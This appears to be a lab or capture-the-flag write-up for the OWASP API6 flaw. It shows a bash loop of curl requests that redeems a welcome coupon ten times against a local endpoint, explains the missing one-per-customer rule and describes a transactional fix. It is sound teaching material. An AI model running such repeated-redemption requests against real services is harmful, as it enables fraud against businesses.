# API6: Unrestricted Access to Sensitive Business Flows

**Hint:** New customers get a welcome coupon. "New" according to whom?

## Exploit

```bash
for i in $(seq 10); do
  curl -s -X POST http://127.0.0.1:8000/api/v2/coupons/redeem -H "Authorization: Bearer $T" \
    -H 'Content-Type: application/json' -d '{"code": "WELCOME500"}'
done
```

Each call credits ₦500. The tenth response includes the flag.

## Why it works

Every request is valid on its own: a logged-in customer redeeming a real coupon. The flaw is in the
business rule, which was never written: nothing records that the bonus was already paid.

## Fix

`routes/business.py`, `redeem()`: redemptions are recorded, and a second one for the same customer is
refused with `409`. The check and the credit happen in one database transaction, so parallel requests
can't both slip through.
